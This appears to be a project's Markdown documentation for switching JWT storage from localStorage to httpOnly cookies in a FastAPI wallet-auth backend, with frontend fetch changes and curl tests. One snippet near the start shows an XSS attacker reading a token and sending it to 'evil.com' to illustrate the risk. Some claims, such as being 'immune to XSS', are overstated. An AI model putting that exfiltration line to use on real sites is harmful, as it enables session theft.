# httpOnly Cookies Implementation

## Overview

We've implemented **httpOnly cookies** for storing JWT tokens instead of localStorage/sessionStorage. This is a **significant security improvement** that prevents XSS (Cross-Site Scripting) attacks from stealing user tokens.

---

## Why httpOnly Cookies?

### ❌ **Problem with localStorage:**
```javascript
// Vulnerable to XSS attacks
localStorage.setItem('access_token', token);

// Attacker can steal it:
const stolen = localStorage.getItem('access_token');
fetch('https://evil.com/steal', { body: stolen });
```

### ✅ **Solution with httpOnly Cookies:**
```python
# Backend sets cookie (JavaScript CANNOT access this)
response.set_cookie(
    key="access_token",
    value=token,
    httponly=True,  # 🔒 XSS protection
    secure=True,    # 🔒 HTTPS only
    samesite="lax", # 🔒 CSRF protection
)
```

**Benefits:**
- ✅ **Immune to XSS**: JavaScript cannot read httpOnly cookies
- ✅ **Auto-sent**: Browser automatically includes cookies in requests
- ✅ **CSRF Protection**: `samesite` attribute prevents cross-site attacks
- ✅ **Secure by default**: Only sent over HTTPS in production

---

## Backend Implementation

### 1. **Settings Configuration** (`backend/settings.py`)

```python
# Cookie configuration for secure token storage
COOKIE_DOMAIN: str | None = None  # Set to ".streamdotfun.com" in production
COOKIE_SECURE: bool = False  # Set to True in production (requires HTTPS)
COOKIE_SAMESITE: str = "lax"  # "strict", "lax", or "none"
```

**Environment Variables:**
```bash
# Development (HTTP allowed)
COOKIE_SECURE=false
COOKIE_SAMESITE=lax

# Production (HTTPS required)
COOKIE_DOMAIN=.streamdotfun.com
COOKIE_SECURE=true
COOKIE_SAMESITE=lax
```

---

### 2. **Helper Functions** (`backend/routes/wallet_auth.py`)

#### Set Cookies:
```python
def set_auth_cookies(response: Response, access_token: str, refresh_token: str) -> None:
    """Set httpOnly cookies for access and refresh tokens."""
    # Access token (short-lived: 1 hour)
    response.set_cookie(
        key="access_token",
        value=access_token,
        max_age=settings.JWT_ACCESS_TOKEN_EXPIRE_MINUTES * 60,
        httponly=True,
        secure=settings.COOKIE_SECURE,
        samesite=settings.COOKIE_SAMESITE,
        domain=settings.COOKIE_DOMAIN,
    )
    
    # Refresh token (long-lived: 30 days)
    response.set_cookie(
        key="refresh_token",
        value=refresh_token,
        max_age=settings.JWT_REFRESH_TOKEN_EXPIRE_DAYS * 24 * 60 * 60,
        httponly=True,
        secure=settings.COOKIE_SECURE,
        samesite=settings.COOKIE_SAMESITE,
        domain=settings.COOKIE_DOMAIN,
    )
```

#### Clear Cookies:
```python
def clear_auth_cookies(response: Response) -> None:
    """Clear authentication cookies on logout."""
    response.delete_cookie(key="access_token", domain=settings.COOKIE_DOMAIN)
    response.delete_cookie(key="refresh_token", domain=settings.COOKIE_DOMAIN)
```

---

### 3. **Updated Auth Endpoints**

#### **POST /auth/verify** - Login
```python
@router.post("/verify", status_code=status.HTTP_200_OK)
async def verify_signature(...) -> JSONResponse:
    # ... signature verification logic ...
    
    # Create tokens
    access_token = create_access_token(wallet_address=user.wallet_address)
    refresh_token = create_refresh_token(wallet_address=user.wallet_address)
    
    # Set cookies instead of returning tokens in JSON
    response = JSONResponse(content={
        "message": "Authentication successful",
        "wallet_address": user.wallet_address,
    })
    set_auth_cookies(response, access_token, refresh_token)
    
    return response
```

**Before (insecure):**
```json
{
  "access_token": "eyJhbGciOi...",
  "refresh_token": "eyJhbGciOi...",
  "token_type": "bearer"
}
```

**After (secure):**
```json
{
  "message": "Authentication successful",
  "wallet_address": "ABC123...XYZ789"
}
```
*Tokens are in httpOnly cookies (not visible to JavaScript)*

---

#### **POST /auth/refresh** - Refresh Token
```python
@router.post("/refresh", status_code=status.HTTP_200_OK)
async def refresh_access_token(
    refresh_token: str | None = Cookie(None),  # Read from cookie
    session: AsyncSession = Depends(get_async_session),
) -> JSONResponse:
    if not refresh_token:
        raise HTTPException(401, "Not authenticated - no refresh token found")
    
    # Verify and create new access token
    payload = verify_token(refresh_token, token_type="refresh")
    wallet_address = payload.get("sub")
    access_token = create_access_token(wallet_address=wallet_address)
    
    # Update cookies
    response = JSONResponse(content={"message": "Token refreshed successfully"})
    set_auth_cookies(response, access_token, refresh_token)
    
    return response
```

---

#### **POST /auth/logout** - Logout
```python
@router.post("/logout", status_code=status.HTTP_200_OK)
async def logout() -> JSONResponse:
    """Clear httpOnly authentication cookies."""
    response = JSONResponse(content={"message": "Logged out successfully"})
    clear_auth_cookies(response)
    
    return response
```

---

### 4. **Updated Authentication Dependency** (`backend/dependencies.py`)

```python
async def get_current_user(
    access_token: str | None = Cookie(None),  # Read from cookie, not Authorization header
    session: AsyncSession = Depends(get_async_session),
) -> User:
    """Get current user from httpOnly cookie."""
    if not access_token:
        raise HTTPException(401, "Not authenticated")
    
    # Verify token and get user
    payload = verify_token(access_token, token_type="access")
    wallet_address = payload.get("sub")
    
    user = await user_repo.get_by_wallet(wallet_address)
    if not user:
        raise HTTPException(404, "User not found")
    
    return user
```

**Before:** Read from `Authorization: Bearer <token>` header  
**After:** Read from `access_token` httpOnly cookie  

---

## Frontend Implementation (Phase 2)

### Changes Required:

#### **1. Login/Signup:**
```typescript
// No manual token storage needed!
const response = await fetch('/api/auth/verify', {
  method: 'POST',
  credentials: 'include',  // ⚠️ Important: send/receive cookies
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ wallet_address, signature, nonce }),
});

// Cookies are automatically set by browser
// No need for: localStorage.setItem('token', ...)
```

#### **2. Protected Requests:**
```typescript
// Cookies are automatically sent
const response = await fetch('/api/saved-configs/', {
  credentials: 'include',  // ⚠️ Important: include cookies
});

// No need for: Authorization: Bearer <token> header
```

#### **3. Logout:**
```typescript
await fetch('/api/auth/logout', {
  method: 'POST',
  credentials: 'include',
});

// Cookies are automatically cleared by server
```

#### **4. API Client Update:**
```typescript
// Update all fetch calls to include credentials
export const apiClient = {
  get: (url: string) => 
    fetch(url, { credentials: 'include' }),
    
  post: (url: string, body: any) =>
    fetch(url, {
      method: 'POST',
      credentials: 'include',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    }),
    
  // ... etc
};
```

---

## Security Considerations

### ✅ **What's Protected:**
- **XSS Attacks**: JavaScript cannot read httpOnly cookies
- **CSRF Attacks**: `samesite` attribute prevents cross-site requests
- **Token Theft**: Tokens never exposed to JavaScript
- **Man-in-the-Middle**: `secure` flag ensures HTTPS-only (in production)

### ⚠️ **Important Notes:**
1. **CORS Configuration**: Must set `credentials: true` and allow specific origins (not `*`)
2. **Production Settings**: Set `COOKIE_SECURE=true` and `COOKIE_DOMAIN=.streamdotfun.com`
3. **Mobile Apps**: httpOnly cookies may be harder to implement in native mobile apps
4. **Subdomain Sharing**: Use `COOKIE_DOMAIN=.streamdotfun.com` to share across subdomains

---

## Migration from Auth0

### What Changed:
- ❌ Removed: `backend/auth.py` (Auth0 JWT verification)
- ❌ Removed: Auth0 imports from `backend/main.py`
- ✅ Updated: `backend/dependencies.py` (cookie-based auth)
- ✅ Updated: `backend/routes/wallet_auth.py` (set cookies instead of JSON tokens)
- ✅ Updated: `backend/settings.py` (added cookie configuration)

---

## Testing

### Manual Testing with curl:

#### 1. **Request Nonce:**
```bash
curl -X POST http://localhost:8000/api/auth/nonce \
  -H "Content-Type: application/json" \
  -d '{"wallet_address": "ABC123..."}'
```

#### 2. **Verify Signature (Login):**
```bash
curl -i -X POST http://localhost:8000/api/auth/verify \
  -H "Content-Type: application/json" \
  -d '{
    "wallet_address": "ABC123...",
    "signature": "...",
    "nonce": "..."
  }'
```

Look for `Set-Cookie` headers in response:
```
Set-Cookie: access_token=eyJhbG...; HttpOnly; Path=/; SameSite=lax
Set-Cookie: refresh_token=eyJhbG...; HttpOnly; Path=/; SameSite=lax
```

#### 3. **Protected Request:**
```bash
curl -X GET http://localhost:8000/api/saved-configs/ \
  -b "access_token=eyJhbG..."  # Send cookie
```

#### 4. **Logout:**
```bash
curl -i -X POST http://localhost:8000/api/auth/logout \
  -b "access_token=eyJhbG...; refresh_token=eyJhbG..."
```

Look for `Set-Cookie` headers with `Max-Age=0` (cookie deletion).

---

## Summary

✅ **Completed:**
- httpOnly cookie implementation for secure token storage
- Updated all auth endpoints to use cookies
- Removed Auth0 dependencies
- Added cookie configuration settings

🚧 **Next Steps:**
1. Install Python dependencies: `pip install -r backend/requirements.txt`
2. Generate JWT_SECRET_KEY and add to `.env`
3. Run database migrations
4. Update frontend to use `credentials: 'include'` in fetch calls
5. Test end-to-end authentication flow

---

## References

- [OWASP: HttpOnly Cookie](https://owasp.org/www-community/HttpOnly)
- [MDN: Set-Cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie)
- [FastAPI: Cookie Parameters](https://fastapi.tiangolo.com/tutorial/cookie-params/)

